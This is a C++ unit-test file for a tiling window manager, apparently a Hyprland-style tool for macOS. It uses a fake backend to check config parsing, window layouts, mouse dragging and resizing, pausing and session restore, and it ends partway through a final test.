// core tests that run on linux and mac
#include "core/Gestures.hpp"
#include "core/Health.hpp"
#include "core/Log.hpp"
#include "core/Quickzsh.hpp"
#include "core/Config.hpp"
#include "core/Bezier.hpp"
#include "core/Settings.hpp"
#include <filesystem>
#include <fstream>
#include "core/WindowManager.hpp"
#include "core/IPC.hpp"
#include "core/HyprCtl.hpp"
#include "common/FrameStats.hpp"
#include "common/Curve.hpp"
#include <cstdlib>
#include <thread>
#include <chrono>
#include <sys/socket.h>
#include <sys/un.h>
#include <unistd.h>
#include <cstring>
#include <cmath>
#include <cstdio>
#include <functional>
#include <string>
#include <vector>

static int g_fail = 0, g_pass = 0;
#define CHECK(cond)                                                                                   \
    do {                                                                                              \
        if (cond) ++g_pass;                                                                           \
        else { ++g_fail; std::fprintf(stderr, "FAIL %s:%d: %s\n", __FILE__, __LINE__, #cond); }      \
    } while (0)
#define NEAR(a, b) CHECK(std::abs((a) - (b)) < 1e-3)

using namespace hm;

static void testBezier() {
    Bezier lin{0, 0, 1, 1};
    NEAR(lin.value(0.5), 0.5);
    Bezier eq{0.23, 1, 0.32, 1}; // easeOutQuint
    CHECK(eq.value(0.0) == 0.0);
    CHECK(eq.value(1.0) == 1.0);
    CHECK(eq.value(0.2) > 0.6); // starts fast
    double last = 0;
    bool   mono = true;
    for (int i = 1; i <= 100; ++i) { double v = eq.value(i / 100.0); mono &= v >= last - 1e-9; last = v; }
    CHECK(mono);
    // the easy spring from the example config
    Spring sp{1, 238.1191, 24.21279333};
    auto s = sp.samples(121);
    CHECK(s.front() == 0.0 && s.back() == 1.0);
    CHECK(sp.settleMs() > 200 && sp.settleMs() < 1500);
    NEAR(sampleCurve({0, 0.5, 1}, 0.25), 0.25);
}

static void testConfig() {
    Config c("../examples/hyprland.conf");
    auto errs = c.load();
    for (auto& e : errs) std::fprintf(stderr, "  config error: %s\n", e.c_str());
    CHECK(errs.empty());
    CHECK(c.getInt("general:border_size") == 2);
    CHECK(c.getStr("general:layout") == "dwindle");
    auto g = c.getGaps("general:gaps_out");
    NEAR(g[0], 20);
    CHECK(c.getInt("decoration:rounding") == 10);
    CHECK(c.getStr("general:col.active_border").find("45deg") != std::string::npos);
    CHECK(c.getStr("hyprcider:animation_method") == "live");

    // binds
    int ws = 0, resize = 0;
    bool sawDesc = false, sawMouse = false, sawRepeatLocked = false;
    for (auto& b : c.binds()) {
        if (b.dispatcher == "workspace" && b.mods == MOD_SUPER) ++ws;
        if (b.submap == "resize") ++resize;
        if (b.description == "Open the browser") sawDesc = b.dispatcher == "exec" && b.arg == "firefox";
        if (b.mouse && b.key == "mouse:272") sawMouse = b.dispatcher == "movewindow";
        if (b.key == "xf86audioraisevolume") sawRepeatLocked = b.repeat && b.locked;
    }
    CHECK(ws == 5); // numbers and the wheel
    CHECK(resize == 5);
    CHECK(sawDesc);
    CHECK(sawMouse);
    CHECK(sawRepeatLocked);

    // animation inheritance
    auto move = c.animation("windowsMove"); // from windows
    NEAR(move.durationMs, 479);
    CHECK(move.curve == "easeOutQuint");
    auto in = c.animation("windowsIn");
    CHECK(in.style == "popin 87%");
    auto bangle = c.animation("borderangle"); // from global
    NEAR(bangle.durationMs, 1000);
    CHECK(c.beziers().has("easeOutQuint"));

    // linux only execs are skipped
    int skipped = 0, kept = 0;
    for (auto& e : c.execs()) (e.skippedBecause.empty() ? kept : skipped)++;
    CHECK(skipped == 5);
    CHECK(kept == 1);

    // rules in both syntaxes
    CHECK(c.windowRules().size() == 3);
    CHECK(c.windowRules()[0].matches[0].first == "class");
    CHECK(c.windowRules()[0].effects.size() == 2);
    CHECK(c.windowRules()[1].effects[0].second == "2 silent");

    // like hyprctl keyword
    CHECK(!c.keyword("general:gaps_in", "8"));
    NEAR(c.getGaps("general:gaps_in")[0], 8);
    CHECK(c.keyword("general:not_a_real_option", "1").has_value());
    CHECK(c.describeOption("general:border_size", false)->starts_with("int: 2"));
}

struct FakeBackend : IBackend {
    std::vector<std::pair<std::vector<FrameChange>, AnimationSpec>> calls;
    std::vector<WindowID> hidden, focused;
    std::vector<std::string> execs;
    void applyFrames(const std::vector<FrameChange>& c, const AnimationSpec& s) override { calls.push_back({c, s}); }
    void focusWindow(WindowID id) override { focused.push_back(id); }
    std::vector<WindowID> closed;
    std::vector<std::string> notes;
    void closeWindow(WindowID id) override { closed.push_back(id); }
    std::map<WindowID, Box> frames;
    std::optional<Box> frameNow(WindowID id) override { auto it = frames.find(id); return it == frames.end() ? std::nullopt : std::optional(it->second); }
    std::vector<Border> borders;
    void showBorders(const std::vector<Border>& b, const AnimationSpec&) override { borders = b; }
    void notify(const std::string& t, int) override { notes.push_back(t); }
    Box drop;
    std::vector<std::string> panels;
    void showDrop(const Box& b) override { drop = b; }
    void showPanel(const std::string& w) override { panels.push_back(w); }
    void hideWindow(WindowID id, const Monitor&) override { hidden.push_back(id); }
    Started exec(const std::string& c, const std::vector<std::pair<std::string, std::string>>&) override { execs.push_back(c); return {.pid = 0, .app = c.substr(0, c.find(' ')), .at = 0}; }
    bool startedBy(const Started& s, const Window& w) override { return s.app == w.bundleID; }
    std::vector<std::function<void()>> timers;
    std::vector<std::pair<pid_t, int>> signals;
    std::vector<std::string> sent;
    std::pair<double, double> cursor{0, 0};
    void after(int, std::function<void()> fn) override { timers.push_back(std::move(fn)); }
    std::map<pid_t, std::function<void()>> gone;
    void whenGone(pid_t p, std::function<void()> fn) override { gone[p] = std::move(fn); }
    void signalProcess(pid_t p, int s) override { signals.push_back({p, s}); }
    void sendKey(uint32_t m, const std::string& k, WindowID to, int state) override { sent.push_back(std::format("{}+{}>{}:{}", m, k, to, state)); }
    void warpCursor(double x, double y) override { cursor = {x, y}; }
    std::pair<double, double> cursorPos() override { return cursor; }
    void runTimers() { auto t = std::move(timers); timers.clear(); for (auto& f : t) f(); }
};

// temp config
struct TempConfig {
    std::filesystem::path dir;
    std::string file;
    TempConfig(const std::string& text, const char* name = "hyprland.conf") {
        char t[] = "/tmp/hyprcider-test-XXXXXX";
        dir  = mkdtemp(t);
        file = (dir / name).string();
        std::FILE* f = std::fopen(file.c_str(), "w");
        std::fputs(text.c_str(), f);
        std::fclose(f);
    }
    ~TempConfig() { std::filesystem::remove_all(dir); }
};

static Monitor testMonitor() {
    Monitor m;
    m.id = 0; m.name = "eDP-1";
    m.full   = {0, 0, 1920, 1080};
    m.usable = {0, 25, 1920, 1055}; // menu bar
    return m;
}

static Window mk(WindowID id, const char* bundle) {
    Window w; w.id = id; w.bundleID = bundle; w.appName = bundle; w.title = bundle; w.frame = {100, 100, 800, 600};
    return w;
}

static void testDwindle() {
    Config c("../examples/hyprland.conf");
    c.load();
    FakeBackend be;
    WindowManager wm(c, be);
    std::vector<std::string> events;
    wm.onEvent = [&](const std::string& n, const std::string& d) { events.push_back(n + ">>" + d); };
    wm.setMonitors({testMonitor()});
    wm.windowOpened(mk(1, "net.kovidgoyal.kitty"));
    auto& w1 = wm.windows().at(1);
    // one window with gaps and border
    CHECK(w1.target == (Box{22, 47, 1876, 1011}));
    CHECK(w1.cls == "kitty");
    CHECK(be.calls.back().second.style == "popin 87%");
    wm.windowOpened(mk(2, "com.apple.Terminal"));
    auto& a = wm.windows().at(1); auto& b = wm.windows().at(2);
    // side by side
    CHECK(a.target.x == 22 && b.target.right() == 1898);
    CHECK(std::abs((b.target.x - a.target.right()) - 14) < 1.01);
    CHECK(a.target.h == b.target.h);
    // the old window moved
    bool sawMove = false;
    for (auto& [ch, spec] : be.calls) for (auto& x : ch) if (x.id == 1 && std::abs(spec.durationMs - 479) < 1) sawMove = true;
    CHECK(sawMove);
    // third one splits the focused window
    wm.windowOpened(mk(3, "org.mozilla.firefox")); // opens on workspace 2
    CHECK(wm.windows().at(3).workspace == 2);
    CHECK(std::ranges::find(be.hidden, 3) != be.hidden.end());
    wm.windowOpened(mk(4, "com.google.Chrome"));
    auto& c4 = wm.windows().at(4); auto& c2 = wm.windows().at(2);
    CHECK(c4.target.x == c2.target.x && c4.target.y > c2.target.y);
    // side by side again
    CHECK(wm.dispatch("togglesplit", "") == "ok");
    CHECK(wm.windows().at(4).target.y == wm.windows().at(2).target.y);
    // resizeactive
    double before = wm.windows().at(4).target.w;
    wm.dispatch("resizeactive", "100 0");
    CHECK(wm.windows().at(4).target.w > before);
    // movefocus
    wm.dispatch("movefocus", "l");
    CHECK(wm.focused() && wm.focused()->id == 2);
    // switch workspace
    be.hidden.clear();
    wm.dispatch("workspace", "2");
    CHECK(be.hidden.size() == 3);
    CHECK(wm.focused() && wm.focused()->id == 3);
    CHECK(std::ranges::find(events, std::string("workspace>>2")) != events.end());
    CHECK(std::ranges::find(events, std::string("openwindow>>1,1,kitty,net.kovidgoyal.kitty")) != events.end());
    // float rule by linux class
    wm.windowOpened(mk(5, "com.apple.systempreferences"));
    CHECK(wm.windows().at(5).floating);
    CHECK(wm.windows().at(5).target.w == 800 && wm.windows().at(5).target.h == 600);
    // closing retiles
    wm.dispatch("workspace", "1");
    wm.windowClosed(4);
    CHECK(wm.windows().at(2).target.h > 900);
    // submap
    CHECK(wm.handleKey(MOD_SUPER | MOD_ALT, "r", true, false));
    CHECK(wm.submap() == "resize");
    CHECK(wm.handleKey(0, "right", true, false));
    CHECK(wm.handleKey(0, "escape", true, false));
    CHECK(wm.submap().empty());
    CHECK(!wm.handleKey(0, "right", true, false));
    CHECK(wm.dispatch("bogus", "") == "Invalid dispatcher bogus");
}

static void testMaster() {
    Config c("../examples/hyprland.conf");
    c.load();
    c.keyword("general:layout", "master");
    FakeBackend be;
    WindowManager wm(c, be);
    wm.setMonitors({testMonitor()});
    wm.windowOpened(mk(1, "a"));
    wm.windowOpened(mk(2, "b")); // 2 becomes master
    wm.windowOpened(mk(4, "c"));
    auto& m = wm.windows().at(4); auto& s1 = wm.windows().at(2); auto& s2 = wm.windows().at(1);
    CHECK(m.target.x == 22);
    CHECK(s1.target.x > m.target.right() && s2.target.x == s1.target.x);
    CHECK(std::abs(m.target.w - (1920 * 0.55 - 22 - 7)) < 1.01);
    wm.dispatch("layoutmsg", "orientationtop");
    CHECK(wm.windows().at(4).target.y == 47 && wm.windows().at(4).target.w > 1800);
    wm.dispatch("layoutmsg", "mfact exact 0.7");
    wm.dispatch("layoutmsg", "orientationleft");
    CHECK(std::abs(wm.windows().at(4).target.w - (1920 * 0.7 - 22 - 7)) < 1.01);
}

// apps with a minimum size
struct StubbornBackend : FakeBackend {
    WindowManager* wm = nullptr;
    std::map<WindowID, std::pair<double, double>> mins;
    std::map<WindowID, Box> late; // only the newest report
    void applyFrames(const std::vector<FrameChange>& c, const AnimationSpec& s) override {
        FakeBackend::applyFrames(c, s);
        for (auto& x : c) {
            Box b = x.to;
            if (auto m = mins.find(x.id); m != mins.end()) { b.w = std::max(b.w, m->second.first); b.h = std::max(b.h, m->second.second); }
            late[x.id] = b;
        }
    }
    int settle() { // report real sizes until it settles
        int rounds = 0;
        for (; !late.empty() && rounds < 50; ++rounds) {
            auto now = std::move(late);
            late.clear();
            for (auto& [id, b] : now) wm->windowSettled(id, b);
        }
        return rounds;
    }
};
static bool onScreen(const Box& b, const Box& a) { return b.x >= a.x && b.y >= a.y && b.right() <= a.right() && b.bottom() <= a.bottom(); }
static int overlaps(WindowManager& wm) {
    int n = 0;
    for (auto& [i, a] : wm.windows()) for (auto& [j, b] : wm.windows())
        if (i < j && std::min(a.target.right(), b.target.right()) - std::max(a.target.x, b.target.x) > 1 &&
            std::min(a.target.bottom(), b.target.bottom()) - std::max(a.target.y, b.target.y) > 1) ++n;
    return n;
}

static void testMinimumSizes() {
    auto sum = [](const std::vector<double>& v) { double s = 0; for (double x : v) s += x; return s; };
    CHECK((shareOut(1000, {1, 1}, {0, 0}) == std::vector<double>{500, 500}));
    CHECK((shareOut(1000, {1, 1}, {700, 0}) == std::vector<double>{700, 300}));
    NEAR(sum(shareOut(1000, {1, 1, 1}, {900, 800, 0})), 1000);
    CHECK(shareOut(1000, {1, 1, 1}, {900, 800, 0})[2] >= 100);

    for (const char* layout : {"dwindle", "master"}) for (const char* preserve : {"0", "1"}) {
        for (int count = 2; count <= 8; ++count) {
            Config c("../examples/hyprland.conf");
            c.load();
            c.keyword("general:layout", layout);
            c.keyword("dwindle:preserve_split", preserve);
            StubbornBackend be;
            WindowManager wm(c, be);
            be.wm = &wm;
            wm.setMonitors({testMonitor()});
            for (int i = 1; i <= count; ++i) {
                be.mins[i] = {500, 300};
                wm.windowOpened(mk(i, "app"));
                CHECK(be.settle() < 50); // settled
            }
            for (auto& [id, w] : wm.windows()) {
                CHECK(onScreen(w.target, testMonitor().usable));
                CHECK(w.target.w >= 500 && w.target.h >= 300);
            }
            if (count <= 4) CHECK(overlaps(wm) == 0); // four fit
            for (auto& [i, a] : wm.windows()) for (auto& [j, b] : wm.windows()) // none fully hidden
                if (i < j) CHECK(std::abs(a.target.x - b.target.x) >= 31 || std::abs(a.target.y - b.target.y) >= 31);
        }
    }
    // the split moves instead
    Config c("../examples/hyprland.conf");
    c.load();
    StubbornBackend be;
    WindowManager wm(c, be);
    be.wm = &wm;
    wm.setMonitors({testMonitor()});
    be.mins[2] = {1200, 200};
    wm.windowOpened(mk(1, "a"));
    wm.windowOpened(mk(2, "b"));
    be.settle();
    CHECK(wm.windows().at(2).target.w >= 1200 && wm.windows().at(2).target.right() == 1898);
    CHECK(overlaps(wm) == 0 && wm.windows().at(1).target.y == wm.windows().at(2).target.y);
    // bigger than the screen
    be.mins[2] = {2500, 2000};
    wm.dispatch("togglesplit", "");
    wm.windowSettled(2, Box{0, 0, 2500, 2000});
    CHECK(wm.windows().at(2).target.x == 0 && wm.windows().at(2).target.y == 25);
    // closing gives the room back
    wm.windowClosed(2);
    CHECK(wm.windows().at(1).target == (Box{22, 47, 1876, 1011}));
}

static void testMouse(const char* path) { // super drag in both config types
    Config c(path);
    c.load();
    FakeBackend be;
    WindowManager wm(c, be);
    Monitor second = testMonitor();
    second.id = 1; second.name = "DP-1"; second.full.x = second.usable.x = 1920;
    wm.setMonitors({testMonitor(), second});
    for (int i = 1; i <= 3; ++i) wm.windowOpened(mk(i, "app")); // 1 left 2 top right 3 bottom right
    auto box = [&](int i) { return wm.windows().at(i).target; };
    const Box left = box(1), tr = box(2), br = box(3);
    CHECK(left.right() < tr.x && tr.bottom() < br.y);

    CHECK(!wm.handleButton(0, 272, true, 300, 300)); // plain click
    CHECK(!wm.handleButton(0, 272, false, 300, 300));
    CHECK(wm.handleButton(MOD_SUPER, 272, true, 300, 300));  // no movement no change
    CHECK(wm.handleButton(MOD_SUPER, 272, false, 300, 300));
    CHECK(box(1) == left && !wm.windows().at(1).floating);

    // carry 1 to the lower half of 3
    wm.handleButton(MOD_SUPER, 272, true, 300, 300);
    wm.handleMotion(400, 400);
    CHECK(wm.windows().at(1).floating && box(2).x < 100);
    CHECK(std::abs(box(1).cx() - 400) < 2 && std::abs(box(1).cy() - 400) < 2);
    CHECK(!be.calls.empty() && !be.calls.back().second.enabled); // no easing
    wm.handleMotion(1500, 900);
    CHECK(wm.handleButton(MOD_SUPER, 272, false, 1500, 900));
    CHECK(!wm.windows().at(1).floating && !wm.dragging());
    CHECK(overlaps(wm) == 0 && box(1).x <= 1500 && box(1).right() >= 1500 && box(1).y <= 900 && box(1).bottom() >= 900);

    // resize with the right button
    int west = 0, east = 0;
    for (int i = 1; i <= 3; ++i) { if (box(i).x < 30 && box(i).right() < 1800) west = i; if (box(i).right() > 1890 && box(i).x > 30) east = i; }
    if (west && east) {
        const double w0 = box(west).w;
        const double gx = box(west).right() - 10, gy = box(west).cy();
        CHECK(wm.handleButton(MOD_SUPER, 273, true, gx, gy));
        wm.handleMotion(gx - 60, gy);
        wm.handleMotion(gx - 100, gy);
        CHECK(std::abs(box(west).w - (w0 - 100)) < 3);
        CHECK(wm.handleButton(MOD_SUPER, 273, false, gx - 100, gy));
        CHECK(overlaps(wm) == 0);
        // grabbed at the screen edge
        const double w1 = box(west).w;
        wm.handleButton(MOD_SUPER, 273, true, box(west).x + 5, gy);
        wm.handleMotion(box(west).x + 85, gy);
        wm.handleButton(MOD_SUPER, 273, false, box(west).x + 85, gy);
        CHECK(std::abs(box(west).w - (w1 + 80)) < 3);
    } else CHECK(!"windows side by side");

    // to the other monitor
    wm.handleButton(MOD_SUPER, 272, true, box(2).cx(), box(2).cy());
    wm.handleMotion(2500, 500);
    wm.handleButton(MOD_SUPER, 272, false, 2500, 500);
    CHECK(wm.windows().at(2).monitor == 1 && wm.windows().at(2).workspace == 2 && box(2).x == 1942);

    // floating
    wm.dispatch("focuswindow", "address:0x3");
    wm.dispatch("togglefloating", "");
    Box f = box(3);
    wm.handleButton(MOD_SUPER, 272, true, f.cx(), f.cy());
    wm.handleButton(MOD_SUPER, 272, false, f.cx() + 30, f.cy() - 20);
    CHECK(wm.windows().at(3).floating && std::abs(box(3).x - f.x - 30) < 2 && std::abs(box(3).y - f.y + 20) < 2);
    f = box(3);
    wm.handleButton(MOD_SUPER, 273, true, f.x + 5, f.y + 5);
    wm.handleButton(MOD_SUPER, 273, false, f.x + 45, f.y + 25);
    CHECK(std::abs(box(3).x - f.x - 40) < 2 && std::abs(box(3).right() - f.right()) < 2 && std::abs(box(3).h - f.h + 20) < 2);

    // super scroll
    CHECK(!wm.handleScroll(0, true));
    const int before = wm.focusedMonitor()->activeWorkspace;
    wm.dispatch("workspace", "1");
    wm.windowOpened(mk(9, "b"));
    wm.dispatch("movetoworkspacesilent", "7");
    CHECK(wm.handleScroll(MOD_SUPER, true));
    CHECK(wm.handleScroll(MOD_SUPER, true)); // too soon after the last one
    CHECK(wm.focusedMonitor()->activeWorkspace != 1 || before != 1);
}

// cases where resizing used to stop working
static void testResizeKeepsWorking() {
    for (const char* layout : {"dwindle", "master"}) {
        Config c("../examples/hyprland.lua");
        c.load();
        c.keyword("general:layout", layout);
        FakeBackend be;
        WindowManager wm(c, be);
        wm.setMonitors({testMonitor()});
        wm.windowOpened(mk(1, "a"));
        wm.windowOpened(mk(2, "b"));
        const int west = wm.windows().at(1).target.x < wm.windows().at(2).target.x ? 1 : 2, east = 3 - west;
        auto box = [&](int i) { return wm.windows().at(i).target; };
        for (int round = 0; round < 6; ++round) {
            const double by = round % 2 ? 300 : -300, w0 = box(west).w, x = box(west).right() + 3, y = 500; // in the gap
            CHECK(wm.handleButton(MOD_SUPER, 273, true, x, y));
            CHECK(wm.dragging());
            for (int i = 1; i <= 30; ++i) {
                const Box a = box(west), b = box(east);
                wm.handleMotion(x + by * i / 30, y);
                CHECK(be.calls.back().second.interim);
                wm.windowSettled(west, a); // slow app with its old size
                wm.windowSettled(east, b);
            }
            wm.handleButton(MOD_SUPER, 273, false, x + by, y);
            CHECK(!be.calls.back().second.interim && be.calls.back().first.size() == 2); // checked once at the end
            CHECK(std::abs(box(west).w - w0 - by) < 3);
            CHECK(wm.windows().at(1).minW == 0 && wm.windows().at(2).minW == 0);
        }
        // missed release
        const double x = box(west).right() - 5, w0 = box(west).w;
        wm.handleButton(MOD_SUPER, 273, true, x, 500);
        wm.handleMotion(x - 50, 500);
        CHECK(wm.handleButton(MOD_SUPER, 273, true, x - 50, 500));
        wm.handleMotion(x - 100, 500);
        wm.handleButton(MOD_SUPER, 273, false, x - 100, 500);
        CHECK(std::abs(box(west).w - (w0 - 100)) < 3 && !wm.dragging());
        // wrong minimum is forgotten
        wm.windowRefused(west, 900, 0);
        CHECK(wm.windows().at(west).minW == 900);
        wm.windowSettled(west, Box{box(west).x, box(west).y, 700, box(west).h});
        CHECK(wm.windows().at(west).minW == 0);
    }
}

// native tabs
static void testNoHoles() {
    for (const char* layout : {"dwindle", "master"}) {
        Config c("../examples/hyprland.lua");
        c.load();
        c.keyword("general:layout", layout);
        FakeBackend be;
        WindowManager wm(c, be);
        wm.setMonitors({testMonitor()});
        for (int i = 1; i <= 4; ++i) wm.windowOpened(mk(i, "a"));
        const Box t3 = wm.windows().at(3).target;
        wm.dispatch("focuswindow", "address:0x3");
        wm.windowReplaced(3, 33, "tab", t3);
        CHECK(wm.windows().size() == 4 && !wm.windows().contains(3) && wm.windows().at(33).target == t3);
        CHECK(wm.focused() && wm.focused()->id == 33 && wm.focused()->title == "tab");
        wm.retileAll();
        CHECK(wm.windows().at(33).target == t3 && overlaps(wm) == 0);
        for (int gone : {33, 1, 4, 2}) { // no holes
            wm.windowClosed(gone);
            double area = 0;
            for (auto& [id, w] : wm.windows()) area += (w.target.w + 14) * (w.target.h + 14);
            if (!wm.windows().empty()) CHECK(area > 1876.0 * 1011 && overlaps(wm) == 0);
        }
    }
}

// closing the settings reloads and puts everything back in place
static void testReloadAndRetile() {
    char dir[] = "/tmp/hyprcider-test-XXXXXX";
    CHECK(mkdtemp(dir));
    const std::string path = std::string(dir) + "/hyprland.lua";
    std::filesystem::copy_file("../examples/hyprland.lua", path);
    Config c(path);
    c.load();
    FakeBackend be;
    WindowManager wm(c, be);
    wm.setMonitors({testMonitor()});
    for (int i = 1; i <= 3; ++i) wm.windowOpened(mk(i, "a"));
    for (auto& [id, w] : wm.windows()) be.frames[id] = w.target;
    be.calls.clear();
    wm.reloadAndRetile();
    CHECK(be.calls.empty()); // nothing moves when its all in place
    const Box t2 = wm.windows().at(2).target;
    be.frames[2] = Box{t2.x + 60, t2.y + 40, t2.w - 100, t2.h}; // moved without us noticing
    wm.retileAll();
    CHECK(be.calls.empty());
    wm.reloadAndRetile();
    CHECK(be.calls.size() == 1 && be.calls[0].first.size() == 1);
    CHECK(be.calls[0].first[0].id == 2 && be.calls[0].first[0].to == t2);
    for (auto& [id, w] : wm.windows()) be.frames[id] = w.target;
    wm.pause(true);
    be.calls.clear();
    be.frames[2] = Box{t2.x + 60, t2.y + 40, t2.w - 100, t2.h};
    wm.reloadAndRetile();
    CHECK(be.calls.empty()); // paused windows stay where they were put
    be.frames[2] = t2;
    wm.pause(false);
    Settings s(Settings::pathFor(path));
    s.set("general:gaps_out", "50");
    CHECK(s.save());
    wm.reloadAndRetile(); // picks up the file too
    NEAR(c.getGaps("general:gaps_out")[0], 50);
    CHECK(wm.windows().at(1).target.x >= 50 && overlaps(wm) == 0);
    std::filesystem::remove_all(dir);
}

static void testPause() {
    for (const char* layout : {"dwindle", "master", "scrolling", "monocle"}) {
        TempConfig f(std::format("general:layout = {}\nbindm = SUPER, mouse:272, movewindow\n", layout));
        Config c(f.file);
        c.load();
        FakeBackend be;
        WindowManager wm(c, be);
        wm.setMonitors({testMonitor()});
        for (int i = 1; i <= 3; ++i) wm.windowOpened(mk(i, "a"));
        for (auto& [id, w] : wm.windows()) be.frames[id] = w.target;
        std::map<WindowID, Box> tiles;
        for (auto& [id, w] : wm.windows()) tiles[id] = w.target;
        CHECK(wm.dispatch("pausetiling", "") == "ok" && wm.paused());
        be.calls.clear();
        const Box mine{300, 200, 500, 400};
        be.frames[3] = mine;
        wm.windowFrameChanged(3, mine, true); // the user moves it
        wm.reloadConfig();
        CHECK(be.calls.empty() && wm.windows().at(3).target == mine);
        wm.windowOpened(mk(4, "b")); // a new one stays where it opened
        CHECK(wm.windows().at(4).target == (Box{100, 100, 800, 600}) && wm.windows().at(3).target == mine);
        wm.dispatch("workspace", "5"); // workspaces still work
        wm.dispatch("workspace", "1");
        CHECK(wm.windows().at(3).target == mine && wm.windows().at(3).frame == mine);
        be.frames[4] = wm.windows().at(4).target;
        // carrying one with super moves just that one
        be.cursor = {550, 300};
        wm.dispatch("focuswindow", "address:0x3");
        wm.handleButton(MOD_SUPER, 272, true, 350, 550);
        wm.handleMotion(400, 580);
        wm.handleButton(MOD_SUPER, 272, false, 400, 580);
        CHECK(!wm.windows().at(3).floating);
        wm.windowClosed(4);
        for (auto& [id, w] : wm.windows()) be.frames[id] = w.target;
        wm.dispatch("pausetiling", "off");
        CHECK(!wm.paused());
        if (std::string(layout) != "scrolling") for (auto& [id, b] : tiles) CHECK(wm.windows().at(id).target == b);
    }
}

// the highlight has to be where the window really lands
static void testDropPreview() {
    for (const char* layout : {"dwindle", "master", "scrolling", "monocle"}) {
        for (auto [x, y] : {std::pair{200.0, 200.0}, {1700.0, 200.0}, {1700.0, 900.0}, {960.0, 500.0}, {300.0, 1000.0}}) {
            Config c("../examples/hyprland.lua");
            c.load();
            c.keyword("general:layout", layout);
            FakeBackend be;
            WindowManager wm(c, be);
            wm.setMonitors({testMonitor()});
            for (int i = 1; i <= 4; ++i) wm.windowOpened(mk(i, "a"));
            const Box from = wm.windows().at(4).target;
            be.cursor = {from.cx(), from.cy()};
            CHECK(wm.handleButton(MOD_SUPER, 272, true, from.cx(), from.cy()));
            wm.handleMotion(from.cx() + 30, from.cy() + 30);
            const WindowID carried = [&] { for (auto& [id, w] : wm.windows()) if (w.floating) return id; return (WindowID)0; }();
            CHECK(carried != 0);
            std::map<WindowID, Box> others;
            wm.handleMotion(x, y);
            const Box seen = be.drop;
            CHECK(!seen.empty());
            for (auto& [id, w] : wm.windows()) if (id != carried) others[id] = w.target;
            wm.handleMotion(x + 1, y);
            wm.handleMotion(x, y);
            for (auto& [id, b] : others) CHECK(wm.windows().at(id).target == b); // looking doesnt move anything
            wm.handleButton(MOD_SUPER, 272, false, x, y);
            CHECK(wm.windows().at(carried).target.near(seen, 1.5));
            CHECK(be.drop.empty());
        }
    }
}

static Window known(WindowID id, const char* bundle, const char* title, pid_t pid = 7) { Window w = mk(id, bundle); w.title = title; w.pid = pid; return w; }

static void testSession() {
    for (const char* layout : {"dwindle", "master", "scrolling", "monocle"}) {
        Config c("../examples/hyprland.lua");
        c.load();
        c.keyword("general:layout", layout);
        std::string text;
        std::map<WindowID, Box> was;
        int wantStacked = 0;
        {
            FakeBackend be;
            WindowManager wm(c, be);
            wm.setMonitors({testMonitor()});
            for (int i = 1; i <= 4; ++i) wm.windowOpened(known(i, "a", i % 2 ? "secret odd" : "secret even"));
            if (std::string(layout) == "dwindle") { wm.dispatch("layoutmsg", "splitratio exact 1.4"); wm.dispatch("togglesplit", ""); }
            for (int i = 5; i <= 7; ++i) { wm.windowOpened(known(i, "b", "mail")); wm.dispatch("movetoworkspacesilent", std::format("3,address:0x{:x}", i)); }
            wm.windowOpened(known(8, "c", "notes"));
            wm.dispatch("setfloating", "address:0x8");
            wm.dispatch("movetoworkspacesilent", "special:notes,address:0x8");
            wm.windowOpened(known(9, "d", "x"));
            wm.dispatch("movetoworkspacesilent", "name:music,address:0x9");
            wm.dispatch("workspace", "3");
            wm.dispatch("focuswindow", "address:0x7");
            wm.dispatch("moveintoorcreategroup", "l");
            if (!wm.windows().at(7).group) wm.dispatch("moveintoorcreategroup", "r");
            for (auto& [id, w] : wm.windows()) { was[id] = w.target; wantStacked += w.group != 0; }
            text = wm.session();
        }
        CHECK(text.find("secret") == std::string::npos); // titles stay private
        // the same windows after a restart
        {
            FakeBackend be;
            WindowManager wm(c, be);
            wm.setMonitors({testMonitor()});
            wm.remember(text, true);
            std::vector<Window> found;
            for (int i = 1; i <= 9; ++i) found.push_back(known(i, i <= 4 ? "a" : i <= 7 ? "b" : i == 8 ? "c" : "d", "changed"));
            found.push_back(known(20, "new", "opened since"));
            wm.windowsFound(found);
            auto& w = wm.windows();
            CHECK(wm.monitors()[0].activeWorkspace == 3);
            for (int i = 1; i <= 4; ++i) CHECK(w.at(i).workspace == 1);
            for (int i = 5; i <= 7; ++i) CHECK(w.at(i).workspace == 3);
            CHECK(w.at(8).floating && wm.workspaceName(w.at(8).workspace) == "special:notes");
            CHECK(wm.workspaceName(w.at(9).workspace) == "music");
            CHECK(w.at(20).workspace == 3); // still in view
            const auto before = std::ranges::count_if(was, [&](auto& p) { return p.first >= 5 && p.first <= 7; });
            CHECK(before == 3);
            int stacked = 0, behind = 0;
            for (int i = 5; i <= 7; ++i) { stacked += w.at(i).group != 0; behind += w.at(i).behind; }
            CHECK(stacked == wantStacked && behind == wantStacked / 2);
            CHECK(std::ranges::find(be.hidden, 1) != be.hidden.end() && std::ranges::find(be.hidden, 8) != be.hidden.end());
            wm.dispatch("workspace", "1");
            for (int i = 1; i <= 4; ++i) CHECK(w.at(i).target.near(was[i], 1.5)); // same splits
            CHECK(!wm.stillReturning());
        }
        // new numbers after a login and apps that open one by one
        {
            FakeBackend be;
            WindowManager wm(c, be);
            wm.setMonitors({testMonitor()});
            wm.remember(text, false);
            wm.windowsFound({known(101, "a", "secret odd"), known(102, "a", "secret even")});
            CHECK(wm.stillReturning());
            for (int i = 3; i <= 9; ++i) wm.windowOpened(known(100 + i, i <= 4 ? "a" : i <= 7 ? "b" : i == 8 ? "c" : "d", "changed"));
            auto& w = wm.windows();
            for (int i = 1; i <= 4; ++i) CHECK(w.at(100 + i).workspace == 1);
            for (int i = 5; i <= 7; ++i) CHECK(w.at(100 + i).workspace == 3);
            CHECK(!wm.stillReturning());
            wm.dispatch("workspace", "1");
            for (int i = 1; i <= 4; ++i) CHECK(w.at(100 + i).target.near(was[i], 1.5));
            wm.windowOpened(known(120, "a", "one more")); // nothing left to match
            CHECK(w.at(120).workspace == 1);
        }
        // a broken file does no harm
        for (std::string bad : {std::string("hyprcider-session 1\nwindow 1 7 1 000 0 0 0 0 0 0 0\ta\nworkspace 1 1\t1\teDP-1\t") + layout + "\ts s s 9 w\n", std::string("nonsense"), std::string(), text.substr(0, text.size() / 2)}) {
            FakeBackend be;
            WindowManager wm(c, be);
            wm.setMonitors({testMonitor()});
            wm.remember(bad, true);
            wm.windowsFound({known(1, "a", "x"), known(2, "a", "y")});
            CHECK(wm.windows().size() == 2 && !wm.windows().at(1).target.empty());
        }
    }
}

// a number can only be on one desktop
static void testSessionDesktops() {
    Config c("../examples/hyprland.lua");
    c.load();
    std::string text;
